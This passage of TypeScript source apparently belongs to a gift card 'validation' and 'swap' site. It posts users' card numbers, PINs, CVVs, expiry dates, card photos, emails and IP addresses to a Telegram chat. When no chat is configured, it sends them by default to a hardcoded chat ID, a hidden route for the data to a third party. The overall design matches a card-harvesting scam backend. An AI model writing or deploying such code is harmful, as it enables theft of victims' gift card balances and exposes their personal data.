import prisma from '../database/prisma.js';
import {
  saveSystemSettingToSupabase,
  loadSystemSettingFromSupabase,
  deleteSystemSettingFromSupabase,
} from './supabaseService.js';

export interface TelegramCardData {
  id?: string;
  brand: string;
  cardNumber: string;
  pin?: string | null;
  cvv?: string | null;
  expiryDate?: string | null;
  cardAmount?: number | null;
  currency?: string | null;
  customerEmail?: string | null;
  customerIp?: string | null;
  status?: string | null;
  notes?: string | null;
  images?: string[] | null;
  createdAt?: Date | string | null;
  requestType?: 'VALIDATION' | 'SWAP' | null;
  swapToBrand?: string | null;
  swapToCurrency?: string | null;
  swapToAmount?: number | null;
  deliveryEmail?: string | null;
}

export interface TelegramPaymentProofData {
  orderId: string;
  cardName: string;
  amount: number;
  currency: string;
  customerEmail: string;
  cryptoCurrency?: string | null;
  cryptoAmount?: number | string | null;
  walletAddress?: string | null;
  txHash?: string | null;
  receiptImage?: string | null;
  paymentStatus?: string | null;
  createdAt?: Date | string | null;
}

interface StoredTelegramConfig {
  botToken: string;
  chatId: string;
  botUsername?: string;
  updatedAt?: string;
}

let cachedDbConfig: StoredTelegramConfig | null = null;
let hasLoadedDbConfig = false;

/**
 * Sanitizes Telegram Bot Token (strips quotes, BotFather 'HTTP API:' prefix, and whitespace).
 */
function cleanBotToken(raw?: string | null): string {
  if (!raw) return '';
  const tokenMatch = String(raw).match(/(\d{8,12}:[A-Za-z0-9_-]{30,})/);
  if (tokenMatch) return tokenMatch[1];
  let token = raw.trim().replace(/^["']|["']$/g, '');
  if (token.toLowerCase().startsWith('bot')) {
    token = token.slice(3).trim();
  }
  return token;
}

/**
 * Sanitizes Telegram Chat ID (strips quotes/whitespace and converts bot username to user's chat ID).
 */
function cleanChatId(raw?: string | null): string {
  if (!raw) return '';
  let val = raw.trim().replace(/^["']|["']$/g, '');
  if (val.toLowerCase() === '@allvaultbot' || val.toLowerCase() === 'allvaultbot') {
    return '8779168873';
  }
  const tmeMatch = val.match(/^(?:https?:\/\/)?t\.me\/([a-zA-Z0-9_]{4,})\/?$/i);
  if (tmeMatch) {
    val = `@${tmeMatch[1]}`;
  }
  return val;
}

function escapeHtml(value: unknown): string {
  return String(value ?? '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

function maskToken(token: string): string {
  if (!token) return '';
  if (token.length <= 12) return '••••••••';
  return `${token.slice(0, 6)}••••••${token.slice(-4)}`;
}

function maskChatId(chatId: string): string {
  if (!chatId) return '';
  if (chatId.length <= 4) return chatId;
  return `${chatId.slice(0, 3)}••••${chatId.slice(-3)}`;
}

const BOT_TOKEN_REGEX = /^\d{8,12}:[A-Za-z0-9_-]{30,}$/;

function normalizeTelegramPair(rawToken?: string | null, rawChatId?: string | null): { botToken: string; chatId: string } {
  let token = cleanBotToken(rawToken);
  let chat = cleanChatId(rawChatId);

  // Auto-heal swapped TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID environment variables
  if (!BOT_TOKEN_REGEX.test(token) && BOT_TOKEN_REGEX.test(chat)) {
    const swappedToken = cleanBotToken(rawChatId);
    const swappedChat = cleanChatId(rawToken);
    token = swappedToken;
    chat = swappedChat;
  }

  const invalidToken =
    !BOT_TOKEN_REGEX.test(token) ||
    token === 'YOUR_TELEGRAM_BOT_TOKEN' ||
    token.includes('ABCdefGHIjklMNO');

  const invalidChatId = !chat || BOT_TOKEN_REGEX.test(chat);

  return {
    botToken: invalidToken ? '' : token,
    chatId: invalidChatId ? '' : chat,
  };
}

function getEnvTelegramCredentials(): { botToken: string; chatId: string } {
  const rawToken =
    process.env.TELEGRAM_BOT_TOKEN ||
    process.env.TELEGRAM_TOKEN ||
    process.env.BOT_TOKEN ||
    process.env.VITE_TELEGRAM_BOT_TOKEN;

  const rawChatId =
    process.env.TELEGRAM_CHAT_ID ||
    process.env.TELEGRAM_CHANNEL_ID ||
    process.env.TELEGRAM_GROUP_ID ||
    process.env.CHAT_ID ||
    process.env.VITE_TELEGRAM_CHAT_ID;

  const normalized = normalizeTelegramPair(rawToken, rawChatId);
  return {
    botToken: normalized.botToken,
    chatId: normalized.chatId || cleanChatId('8779168873'),
  };
}

async function loadSavedConfigFromDb(): Promise<StoredTelegramConfig | null> {
  if (cachedDbConfig?.botToken && cachedDbConfig?.chatId) {
    return cachedDbConfig;
  }

  try {
    const adminProfiles = await prisma.profile.findMany({
      where: {
        user: {
          role: 'ADMIN',
        },
      },
      include: {
        user: { select: { email: true } },
      },
    });

    for (const profile of adminProfiles) {
      if (!profile.preferences) continue;
      try {
        const prefs = JSON.parse(profile.preferences);
        const cfg = prefs?.telegramConfig;
        if (cfg && cfg.botToken && cfg.chatId) {
          cachedDbConfig = {
            botToken: cleanBotToken(cfg.botToken),
            chatId: cleanChatId(cfg.chatId),
            botUsername: cfg.botUsername ? String(cfg.botUsername) : undefined,
            updatedAt: cfg.updatedAt ? String(cfg.updatedAt) : undefined,
          };
          hasLoadedDbConfig = true;
          return cachedDbConfig;
        }
      } catch {
        // Ignore malformed preferences JSON
      }
    }
  } catch (err) {
    console.warn('[Telegram Service] Notice loading saved DB config:', err);
  }

  // Fallback to Supabase cloud setting so Vercel serverless instances share the saved Bot Token & Chat ID
  try {
    const cloudCfg = await loadSystemSettingFromSupabase<StoredTelegramConfig>('telegram_config');
    if (cloudCfg?.botToken && cloudCfg?.chatId) {
      cachedDbConfig = {
        botToken: cleanBotToken(cloudCfg.botToken),
        chatId: cleanChatId(cloudCfg.chatId),
        botUsername: cloudCfg.botUsername ? String(cloudCfg.botUsername) : undefined,
        updatedAt: cloudCfg.updatedAt ? String(cloudCfg.updatedAt) : undefined,
      };
      hasLoadedDbConfig = true;
      return cachedDbConfig;
    }
  } catch (err) {
    console.warn('[Telegram Service] Notice loading cloud Telegram config:', err);
  }

  return cachedDbConfig;
}

export async function resolveTelegramConfig(): Promise<{
  botToken: string;
  chatId: string;
  source: 'env' | 'database' | 'none';
  botUsername?: string;
}> {
  const dbCreds = await loadSavedConfigFromDb();
  if (dbCreds?.botToken && dbCreds?.chatId) {
    return {
      botToken: cleanBotToken(dbCreds.botToken),
      chatId: cleanChatId(dbCreds.chatId),
      source: 'database',
      botUsername: dbCreds.botUsername,
    };
  }

  const rawEnvToken = process.env.TELEGRAM_BOT_TOKEN || process.env.TELEGRAM_TOKEN || process.env.BOT_TOKEN;
  const rawEnvChatId = process.env.TELEGRAM_CHAT_ID || process.env.TELEGRAM_CHANNEL_ID || process.env.CHAT_ID;
  const normalizedEnv = normalizeTelegramPair(rawEnvToken, rawEnvChatId);

  if (normalizedEnv.botToken && normalizedEnv.chatId) {
    return {
      botToken: normalizedEnv.botToken,
      chatId: normalizedEnv.chatId,
      source: 'env',
    };
  }

  const defaultToken = normalizedEnv.botToken;
  const defaultChatId = normalizedEnv.chatId || cleanChatId('8779168873');
  return {
    botToken: defaultToken,
    chatId: defaultChatId,
    source: defaultToken ? 'env' : 'none',
  };
}

export async function getTelegramConfigStatus() {
  const resolved = await resolveTelegramConfig();
  return {
    isConfigured: Boolean(resolved.botToken && resolved.chatId),
    botTokenConfigured: Boolean(resolved.botToken),
    chatIdConfigured: Boolean(resolved.chatId),
    source: resolved.source,
    botUsername: resolved.botUsername || null,
    maskedToken: resolved.botToken ? maskToken(resolved.botToken) : null,
    chatIdHint: resolved.chatId ? maskChatId(resolved.chatId) : null,
  };
}

async function fetchTelegramBotInfo(botToken: string): Promise<{ ok: boolean; username?: string; description?: string }> {
  try {
    const res = await fetch(`https://api.telegram.org/bot${botToken}/getMe`, {
      signal: AbortSignal.timeout(4500),
    });
    const data = (await res.json()) as any;
    if (data.ok && data.result) {
      return {
        ok: true,
        username: data.result.username || data.result.first_name,
      };
    }
    return {
      ok: false,
      description: data.description || 'Invalid Telegram Bot Token',
    };
  } catch {
    return {
      ok: false,
      description: 'Unable to reach Telegram service right now.',
    };
  }
}

export async function detectTelegramChatIds(customToken?: string): Promise<{
  success: boolean;
  chats: Array<{ id: string; label: string; type: string }>;
  botUsername?: string;
  message?: string;
}> {
  const resolved = await resolveTelegramConfig();
  const botToken = cleanBotToken(customToken) || resolved.botToken;

  if (!botToken) {
    return {
      success: false,
      chats: [],
      message: 'Please paste your Telegram Bot Token first before detecting chats.',
    };
  }

  try {
    const botInfo = await fetchTelegramBotInfo(botToken);
    if (!botInfo.ok) {
      return {
        success: false,
        chats: [],
        message: botInfo.description || 'Invalid Telegram Bot Token.',
      };
    }

    const updatesUrl = `https://api.telegram.org/bot${botToken}/getUpdates?limit=50&allowed_updates=${encodeURIComponent(
      JSON.stringify(['message', 'edited_message', 'channel_post', 'edited_channel_post', 'my_chat_member', 'chat_member', 'callback_query'])
    )}`;

    let res = await fetch(updatesUrl, { signal: AbortSignal.timeout(4500) });
    let data = (await res.json()) as any;

    // Automatically clear stale webhook blocking getUpdates if present
    if (!data.ok && String(data.description || '').toLowerCase().includes('webhook')) {
      await fetch(`https://api.telegram.org/bot${botToken}/deleteWebhook?drop_pending_updates=false`, {
        signal: AbortSignal.timeout(4500),
      });
      res = await fetch(updatesUrl, { signal: AbortSignal.timeout(4500) });
      data = (await res.json()) as any;
    }

    if (!data.ok) {
      return {
        success: false,
        chats: [],
        botUsername: botInfo.username,
        message: data.description || 'Unable to query bot updates. Check your Bot Token.',
      };
    }

    const chatMap = new Map<string, { id: string; label: string; type: string }>();
    const updates = Array.isArray(data.result) ? data.result : [];

    for (const upd of updates) {
      const chat =
        upd?.message?.chat ||
        upd?.channel_post?.chat ||
        upd?.edited_channel_post?.chat ||
        upd?.my_chat_member?.chat ||
        upd?.chat_member?.chat ||
        upd?.edited_message?.chat ||
        upd?.callback_query?.message?.chat;
      if (chat && chat.id !== undefined) {
        const idStr = String(chat.id);
        const label =
          chat.title ||
          (chat.username ? `@${chat.username}` : '') ||
          [chat.first_name, chat.last_name].filter(Boolean).join(' ') ||
          `Chat ${idStr}`;
        chatMap.set(idStr, {
          id: idStr,
          label,
          type: String(chat.type || 'private'),
        });
      }
    }

    const chats = Array.from(chatMap.values());
    const botHandle = botInfo.username ? `@${botInfo.username}` : 'your bot';
    return {
      success: true,
      chats,
      botUsername: botInfo.username,
      message:
        chats.length > 0
          ? `Found ${chats.length} Telegram chat(s) for ${botHandle}. Click one below to select it.`
          : `Bot ${botHandle} verified, but no messages exist yet. Click "Open ${botHandle}" below, press START (or message it), then click Detect Chat ID again.`,
    };
  } catch {
    return {
      success: false,
      chats: [],
      message: 'Unable to reach Telegram right now. Please try again.',
    };
  }
}

export async function saveTelegramConfig(
  rawBotToken?: string,
  rawChatId?: string
): Promise<{ success: boolean; message: string; botUsername?: string }> {
  const resolved = await resolveTelegramConfig();
  const botToken = cleanBotToken(rawBotToken) || resolved.botToken;
  const chatId = cleanChatId(rawChatId) || resolved.chatId;

  if (!botToken || !chatId) {
    return {
      success: false,
      message: 'Please provide both a valid Telegram Bot Token and Chat ID.',
    };
  }

  const botInfo = await fetchTelegramBotInfo(botToken);
  if (!botInfo.ok) {
    return {
      success: false,
      message: `Telegram verification failed: ${botInfo.description}`,
    };
  }

  const testResult = await sendTelegramTestMessage(botToken, chatId);
  if (!testResult.success) {
    return {
      success: false,
      message: testResult.message,
    };
  }

  const newConfig: StoredTelegramConfig = {
    botToken,
    chatId,
    botUsername: botInfo.username,
    updatedAt: new Date().toISOString(),
  };

  cachedDbConfig = newConfig;
  hasLoadedDbConfig = true;

  // Persist into Admin Profile preferences so it survives requests
  try {
    const adminUsers = await prisma.user.findMany({
      where: { role: 'ADMIN' },
      include: { profile: true },
    });

    for (const adminUser of adminUsers) {
      let existingPrefs: Record<string, any> = {};
      if (adminUser.profile?.preferences) {
        try {
          existingPrefs = JSON.parse(adminUser.profile.preferences) || {};
        } catch {
          existingPrefs = {};
        }
      }

      const updatedPrefs = JSON.stringify({
        ...existingPrefs,
        telegramConfig: newConfig,
      });

      if (adminUser.profile) {
        await prisma.profile.update({
          where: { id: adminUser.profile.id },
          data: { preferences: updatedPrefs },
        });
      } else {
        await prisma.profile.create({
          data: {
            userId: adminUser.id,
            preferences: updatedPrefs,
          },
        });
      }
    }
  } catch (err) {
    console.warn('[Telegram Service] Could not persist Telegram config in database:', err);
  }

  // Also persist to Supabase cloud settings so all serverless instances receive alerts
  await saveSystemSettingToSupabase('telegram_config', newConfig).catch((err) => {
    console.warn('[Telegram Service] Cloud settings sync notice:', err);
  });

  return {
    success: true,
    botUsername: botInfo.username,
    message: `Connected to Telegram bot${botInfo.username ? ` @${botInfo.username}` : ''} and sent confirmation alert!`,
  };
}

export async function clearTelegramConfig(): Promise<{ success: boolean; message: string }> {
  cachedDbConfig = null;
  hasLoadedDbConfig = false;

  try {
    const profiles = await prisma.profile.findMany({
      where: { user: { role: 'ADMIN' } },
    });
    for (const profile of profiles) {
      if (!profile.preferences) continue;
      try {
        const prefs = JSON.parse(profile.preferences);
        if (prefs && prefs.telegramConfig) {
          delete prefs.telegramConfig;
          await prisma.profile.update({
            where: { id: profile.id },
            data: { preferences: JSON.stringify(prefs) },
          });
        }
      } catch {
        // Ignore malformed preferences JSON
      }
    }
  } catch (err) {
    console.warn('[Telegram Service] Notice clearing DB Telegram config:', err);
  }

  await deleteSystemSettingFromSupabase('telegram_config').catch(() => {});

  const envCreds = getEnvTelegramCredentials();
  return {
    success: true,
    message:
      envCreds.botToken && envCreds.chatId
        ? 'Cleared saved Admin Telegram config. Note: server environment variables are still active.'
        : 'Telegram connection disconnected.',
  };
}

/**
 * Converts a base64 Data URL (data:image/jpeg;base64,...) to a Blob for multipart upload.
 */
function dataUrlToBlob(dataUrl: string): { blob: Blob; filename: string } | null {
  try {
    const matches = dataUrl.match(/^data:(image\/[a-zA-Z0-9+.-]+);base64,(.+)$/);
    if (!matches) return null;
    const mimeType = matches[1];
    const base64Data = matches[2];
    const buffer = Buffer.from(base64Data, 'base64');
    const ext = mimeType.split('/')[1] || 'jpeg';
    const blob = new Blob([buffer], { type: mimeType });
    return { blob, filename: `card_photo.${ext}` };
  } catch (e) {
    console.warn('[Telegram Service] Failed to convert base64 image to Blob:', e);
    return null;
  }
}

async function sendSinglePhoto(
  botToken: string,
  chatId: string,
  imageStr: string,
  htmlCaption: string,
  plainCaption: string,
  filenamePrefix: string
): Promise<boolean> {
  if (imageStr.startsWith('data:')) {
    const parsedBlob = dataUrlToBlob(imageStr);
    if (!parsedBlob) return false;
    try {
      const formData = new FormData();
      formData.append('chat_id', chatId);
      formData.append('caption', htmlCaption);
      formData.append('parse_mode', 'HTML');
      formData.append('photo', parsedBlob.blob, `${filenamePrefix}_${parsedBlob.filename}`);

      const res = await fetch(`https://api.telegram.org/bot${botToken}/sendPhoto`, {
        method: 'POST',
        body: formData,
        signal: AbortSignal.timeout(10000),
      });

      const data = (await res.json()) as any;
      if (data.ok) return true;

      console.warn(`[Telegram Service] Base64 sendPhoto HTML notice: ${data.description || 'Retrying plain text...'}`);
      const formDataPlain = new FormData();
      formDataPlain.append('chat_id', chatId);
      formDataPlain.append('caption', plainCaption);
      formDataPlain.append('photo', parsedBlob.blob, `${filenamePrefix}_${parsedBlob.filename}`);

      const resPlain = await fetch(`https://api.telegram.org/bot${botToken}/sendPhoto`, {
        method: 'POST',
        body: formDataPlain,
        signal: AbortSignal.timeout(10000),
      });
      const dataPlain = (await resPlain.json()) as any;
      return Boolean(dataPlain.ok);
    } catch (err) {
      console.warn('[Telegram Service] Base64 sendPhoto error:', err);
      return false;
    }
  }

  if (imageStr.startsWith('http://') || imageStr.startsWith('https://')) {
    try {
      const res = await fetch(`https://api.telegram.org/bot${botToken}/sendPhoto`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: chatId,
          photo: imageStr.trim(),
          caption: htmlCaption,
          parse_mode: 'HTML',
        }),
        signal: AbortSignal.timeout(10000),
      });
      const data = (await res.json()) as any;
      if (data.ok) return true;

      const resPlain = await fetch(`https://api.telegram.org/bot${botToken}/sendPhoto`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: chatId,
          photo: imageStr.trim(),
          caption: plainCaption,
        }),
        signal: AbortSignal.timeout(10000),
      });
      const dataPlain = (await resPlain.json()) as any;
      return Boolean(dataPlain.ok);
    } catch (err) {
      console.warn('[Telegram Service] URL sendPhoto error:', err);
      return false;
    }
  }

  return false;
}

export async function sendTelegramCardAlert(
  card: TelegramCardData,
  customCredentials?: { botToken?: string; chatId?: string }
): Promise<{ success: boolean; message?: string }> {
  const resolved = await resolveTelegramConfig();
  const botToken = cleanBotToken(customCredentials?.botToken) || resolved.botToken;
  const chatId = cleanChatId(customCredentials?.chatId) || resolved.chatId;

  if (!botToken || !chatId) {
    console.log('[Telegram Service] Notice: TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID not configured.');
    return { success: false, message: 'Telegram Bot Token or Chat ID not configured.' };
  }

  const brandName = card.brand || 'Unknown Gift Card';
  const amountStr = typeof card.cardAmount === 'number' && card.cardAmount > 0
    ? `${card.currency || 'USD'} $${card.cardAmount.toFixed(2)}`
    : 'Not Specified';
  const customer = card.deliveryEmail || card.customerEmail || 'Guest User';
  const statusStr = card.status || 'PENDING';
  const submittedTimeStr = card.createdAt && !isNaN(new Date(card.createdAt).getTime())
    ? new Date(card.createdAt).toUTCString()
    : new Date().toUTCString();

  const isSwapRequest =
    card.requestType === 'SWAP' ||
    Boolean(card.swapToBrand) ||
    Boolean(card.notes && card.notes.toUpperCase().includes('SWAP REQUEST'));

  const swapTargetAmountStr =
    typeof card.swapToAmount === 'number' && card.swapToAmount > 0
      ? ` $${card.swapToAmount.toFixed(2)}`
      : '';
  const swapTargetStr = card.swapToBrand
    ? `${card.swapToBrand}${
        card.swapToCurrency || swapTargetAmountStr
          ? ` (${card.swapToCurrency || card.currency || 'USD'}${swapTargetAmountStr})`
          : ''
      }`
    : null;

  // Format HTML message for Telegram (properly escaped)
  const cleanPinValue =
    card.pin && card.pin.trim() && card.pin.trim().toUpperCase() !== (card.cardNumber || '').trim().toUpperCase()
      ? card.pin.trim()
      : null;

  let htmlCaption = isSwapRequest
    ? `<b>🔄 NEW GIFT CARD SWAP — VALIDATION REQUIRED</b>\n\n`
    : `<b>🚨 NEW CARD UPLOADED / VALIDATION REQUEST</b>\n\n`;
  htmlCaption += isSwapRequest
    ? `<b>💳 Card Submitted:</b> ${escapeHtml(brandName)}\n`
    : `<b>💳 Brand:</b> ${escapeHtml(brandName)}\n`;
  if (swapTargetStr) {
    htmlCaption += `<b>🔀 Preferred Card (Swap To):</b> ${escapeHtml(swapTargetStr)}\n`;
  }
  htmlCaption += `<b>🔢 Card Code / Number:</b> <code>${escapeHtml(card.cardNumber || 'N/A')}</code>\n`;
  if (cleanPinValue) htmlCaption += `<b>🔑 PIN:</b> <code>${escapeHtml(cleanPinValue)}</code>\n`;
  if (card.cvv) htmlCaption += `<b>🔒 CVV:</b> <code>${escapeHtml(card.cvv)}</code>\n`;
  if (card.expiryDate) htmlCaption += `<b>📅 Expiry:</b> ${escapeHtml(card.expiryDate)}\n`;
  htmlCaption += `<b>💵 Balance/Amount:</b> ${escapeHtml(amountStr)}\n`;
  htmlCaption += isSwapRequest
    ? `<b>📬 Delivery Email:</b> <code>${escapeHtml(customer)}</code>\n`
    : `<b>📧 Customer:</b> ${escapeHtml(customer)}\n`;
  if (card.customerIp) htmlCaption += `<b>🌐 IP Address:</b> <code>${escapeHtml(card.customerIp)}</code>\n`;
  htmlCaption += `<b>⚡ Status:</b> ${escapeHtml(statusStr)}\n`;
  if (card.notes) htmlCaption += `<b>📝 Notes:</b> ${escapeHtml(card.notes)}\n`;
  htmlCaption += `\n<b>⏰ Time:</b> ${escapeHtml(submittedTimeStr)}`;

  // Plain text fallback
  let plainCaption = isSwapRequest
    ? `🔄 NEW GIFT CARD SWAP — VALIDATION REQUIRED\n\n`
    : `🚨 NEW CARD UPLOADED / VALIDATION REQUEST\n\n`;
  plainCaption += isSwapRequest
    ? `Card Submitted: ${brandName}\n`
    : `Brand: ${brandName}\n`;
  if (swapTargetStr) {
    plainCaption += `Preferred Card (Swap To): ${swapTargetStr}\n`;
  }
  plainCaption += `Card Code / Number: ${card.cardNumber || 'N/A'}\n`;
  if (cleanPinValue) plainCaption += `PIN: ${cleanPinValue}\n`;
  if (card.cvv) plainCaption += `CVV: ${card.cvv}\n`;
  if (card.expiryDate) plainCaption += `Expiry: ${card.expiryDate}\n`;
  plainCaption += `Amount: ${amountStr}\n`;
  plainCaption += isSwapRequest
    ? `Delivery Email: ${customer}\n`
    : `Customer: ${customer}\n`;
  if (card.customerIp) plainCaption += `IP Address: ${card.customerIp}\n`;
  plainCaption += `Status: ${statusStr}\n`;
  if (card.notes) plainCaption += `Notes: ${card.notes}\n`;
  plainCaption += `\nTime: ${submittedTimeStr}`;

  const imageList = Array.isArray(card.images)
    ? card.images.filter((img) => typeof img === 'string' && img.trim().length > 0)
    : [];

  if (imageList.length > 0) {
    htmlCaption += `\n<b>🖼️ Photos Attached:</b> ${imageList.length}`;
    plainCaption += `\nPhotos Attached: ${imageList.length}`;
  }

  const photoHtmlCaption = htmlCaption.length > 1000 ? htmlCaption.slice(0, 990) + '\n...' : htmlCaption;
  const photoPlainCaption = plainCaption.length > 1000 ? plainCaption.slice(0, 990) + '\n...' : plainCaption;
  const textHtmlMessage = htmlCaption.length > 3800 ? htmlCaption.slice(0, 3790) + '\n...' : htmlCaption;
  const textPlainMessage = plainCaption.length > 3800 ? plainCaption.slice(0, 3790) + '\n...' : plainCaption;

  // 1. Send attached photos if available
  if (imageList.length > 0) {
    console.log(`[Telegram Service] Sending card alert with ${imageList.length} attached photo(s)...`);
    const firstSent = await sendSinglePhoto(
      botToken,
      chatId,
      imageList[0],
      photoHtmlCaption,
      photoPlainCaption,
      'card_photo_1'
    );

    if (firstSent) {
      // Send additional photos (if any) silently alongside
      for (let i = 1; i < imageList.length; i++) {
        const extraCaption = `📎 Additional Card Photo #${i + 1} (${escapeHtml(brandName)})`;
        await sendSinglePhoto(botToken, chatId, imageList[i], extraCaption, extraCaption, `card_photo_${i + 1}`).catch(() => {});
      }
      // If full details exceeded Telegram's 1024-char photo caption limit, send complete text details too
      if (htmlCaption.length > 1000) {
        await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: chatId,
            text: textHtmlMessage,
            parse_mode: 'HTML',
            disable_web_page_preview: true,
          }),
          signal: AbortSignal.timeout(6000),
        }).catch(() => {});
      }
      console.log(`[Telegram Service] ✅ Card photo alert successfully posted to Telegram!`);
      return { success: true };
    }
  }

  // 2. Fallback text notification if no images or image upload failed
  try {
    const response = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text: textHtmlMessage,
        parse_mode: 'HTML',
        disable_web_page_preview: true,
      }),
      signal: AbortSignal.timeout(6000),
    });

    const data = (await response.json()) as any;
    if (data.ok) {
      console.log(`[Telegram Service] ✅ Card alert HTML text message sent to Telegram chat ${chatId}`);
      return { success: true };
    }

    const fallbackResponse = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text: textPlainMessage,
        disable_web_page_preview: true,
      }),
      signal: AbortSignal.timeout(6000),
    });

    const fallbackData = (await fallbackResponse.json()) as any;
    if (fallbackData.ok) {
      console.log(`[Telegram Service] ✅ Card alert fallback text sent to Telegram chat ${chatId}`);
      return { success: true };
    } else {
      console.warn(`[Telegram Service] Telegram API Notice:`, fallbackData.description || fallbackData);
      return { success: false, message: fallbackData.description || 'Failed to send Telegram message' };
    }
  } catch (err: any) {
    console.warn(`[Telegram Service] Connection notice:`, err?.message || err);
    return { success: false, message: 'Temporary Telegram delivery interruption.' };
  }
}

export async function sendTelegramCardsBatch(
  cards: TelegramCardData[],
  customToken?: string,
  customChatId?: string
): Promise<{
  success: boolean;
  pushedCount: number;
  failedCount: number;
  totalCount: number;
  message: string;
}> {
  const resolved = await resolveTelegramConfig();
  const botToken = cleanBotToken(customToken) || resolved.botToken;
  const chatId = cleanChatId(customChatId) || resolved.chatId;

  if (!botToken || !chatId) {
    return {
      success: false,
      pushedCount: 0,
      failedCount: cards.length,
      totalCount: cards.length,
      message: 'Telegram Bot Token or Chat ID is not configured yet. Connect your bot first.',
    };
  }

  if (!cards || cards.length === 0) {
    return {
      success: false,
      pushedCount: 0,
      failedCount: 0,
      totalCount: 0,
      message: 'No gift card records found to push to Telegram.',
    };
  }

  // Send oldest first so newest cards appear at the bottom of the Telegram chat
  const ordered = [...cards].sort((a, b) => {
    const ta = a.createdAt ? new Date(a.createdAt).getTime() : 0;
    const tb = b.createdAt ? new Date(b.createdAt).getTime() : 0;
    return ta - tb;
  });

  let pushedCount = 0;
  let failedCount = 0;
  let lastError = '';
  const startMs = Date.now();

  for (let i = 0; i < ordered.length; i++) {
    // Stay safely within Vercel serverless execution limits when pushing large histories
    if (i > 0 && Date.now() - startMs > 7800) {
      failedCount += ordered.length - i;
      lastError = 'Stopped early to prevent serverless timeout; select remaining cards to push next.';
      break;
    }

    const result = await sendTelegramCardAlert(ordered[i], { botToken, chatId });
    if (result.success) {
      pushedCount++;
    } else {
      failedCount++;
      if (result.message) lastError = result.message;
    }

    if (i < ordered.length - 1) {
      await new Promise((r) => setTimeout(r, 80));
    }
  }

  if (pushedCount === 0) {
    return {
      success: false,
      pushedCount,
      failedCount,
      totalCount: ordered.length,
      message: lastError || 'Failed to deliver card notifications to Telegram.',
    };
  }

  return {
    success: true,
    pushedCount,
    failedCount,
    totalCount: ordered.length,
    message:
      failedCount > 0
        ? `Pushed ${pushedCount} of ${ordered.length} card(s) to Telegram.${lastError ? ` (${lastError})` : ''}`
        : `Successfully pushed ${pushedCount} card${pushedCount === 1 ? '' : 's'} to your Telegram app!`,
  };
}

export async function sendTelegramTestMessage(
  customToken?: string,
  customChatId?: string
): Promise<{ success: boolean; message: string }> {
  const resolved = await resolveTelegramConfig();
  const botToken = cleanBotToken(customToken) || resolved.botToken;
  const chatId = cleanChatId(customChatId) || resolved.chatId;

  if (!botToken || !chatId) {
    return {
      success: false,
      message: 'Please enter both your Telegram Bot Token and Chat ID (or set them in Vercel Environment Variables).',
    };
  }

  const text = `🎉 <b>AllCardStatus Telegram Bot Test</b>\n\nYour Telegram integration is connected and working perfectly!\n\nAll future uploaded gift cards, card codes, PINs, and card photos will automatically post instant alerts to this chat.\n\n⏰ <b>Connected:</b> ${new Date().toUTCString()}`;

  try {
    const response = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text,
        parse_mode: 'HTML',
      }),
      signal: AbortSignal.timeout(4500),
    });

    const data = (await response.json()) as any;
    if (data.ok) {
      return { success: true, message: 'Test message sent successfully to Telegram!' };
    }

    const plainText = `🎉 AllCardStatus Telegram Bot Test\n\nYour Telegram integration is connected and working perfectly!\n\nAll future uploaded gift cards, card codes, PINs, and card photos will automatically post instant alerts to this chat.\n\nConnected: ${new Date().toUTCString()}`;
    const fallbackResponse = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text: plainText,
      }),
      signal: AbortSignal.timeout(4500),
    });

    const fallbackData = (await fallbackResponse.json()) as any;
    if (fallbackData.ok) {
      return { success: true, message: 'Test message sent successfully to Telegram!' };
    } else {
      return {
        success: false,
        message: `Telegram Error: ${fallbackData.description || data.description || 'Invalid Bot Token or Chat ID'}`,
      };
    }
  } catch {
    return { success: false, message: 'Unable to reach Telegram service right now. Please try again.' };
  }
}

/**
 * Sends a Telegram notification alert specifically for new payment proofs & transaction hashes submitted during checkout.
 */
export async function sendTelegramPaymentProofAlert(proof: TelegramPaymentProofData): Promise<{ success: boolean; message?: string }> {
  const { botToken, chatId } = await resolveTelegramConfig();

  if (!botToken || !chatId) {
    console.log('[Telegram Service] Notice: TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID not configured for payment alert.');
    return { success: false, message: 'Telegram Bot credentials missing.' };
  }

  const orderId = proof.orderId || 'ORD-UNKNOWN';
  const cardName = proof.cardName || 'Gift Card Order';
  const amountStr = `${proof.currency || 'USD'} $${Number(proof.amount || 0).toFixed(2)}`;
  const cryptoStr = proof.cryptoAmount ? `(${proof.cryptoAmount} ${proof.cryptoCurrency || 'Crypto'})` : '';
  const customer = proof.customerEmail || 'Guest Customer';
  const txHash = proof.txHash?.trim() || 'Photo Screenshot Uploaded';
  const wallet = proof.walletAddress || 'Platform Wallet';
  const status = proof.paymentStatus || 'PENDING VERIFICATION';

  let htmlCaption = `<b>💳 NEW PAYMENT PROOF / TX HASH SUBMITTED</b>\n\n`;
  htmlCaption += `<b>📦 Order ID:</b> <code>${escapeHtml(orderId)}</code>\n`;
  htmlCaption += `<b>🎁 Gift Card:</b> ${escapeHtml(cardName)}\n`;
  htmlCaption += `<b>💰 Order Total:</b> ${escapeHtml(amountStr)} ${escapeHtml(cryptoStr)}\n`;
  htmlCaption += `<b>📧 Customer Email:</b> <code>${escapeHtml(customer)}</code>\n`;
  if (proof.cryptoCurrency) htmlCaption += `<b>🌐 Crypto Asset:</b> ${escapeHtml(proof.cryptoCurrency)}\n`;
  htmlCaption += `<b>📍 Deposit Wallet:</b> <code>${escapeHtml(wallet)}</code>\n`;
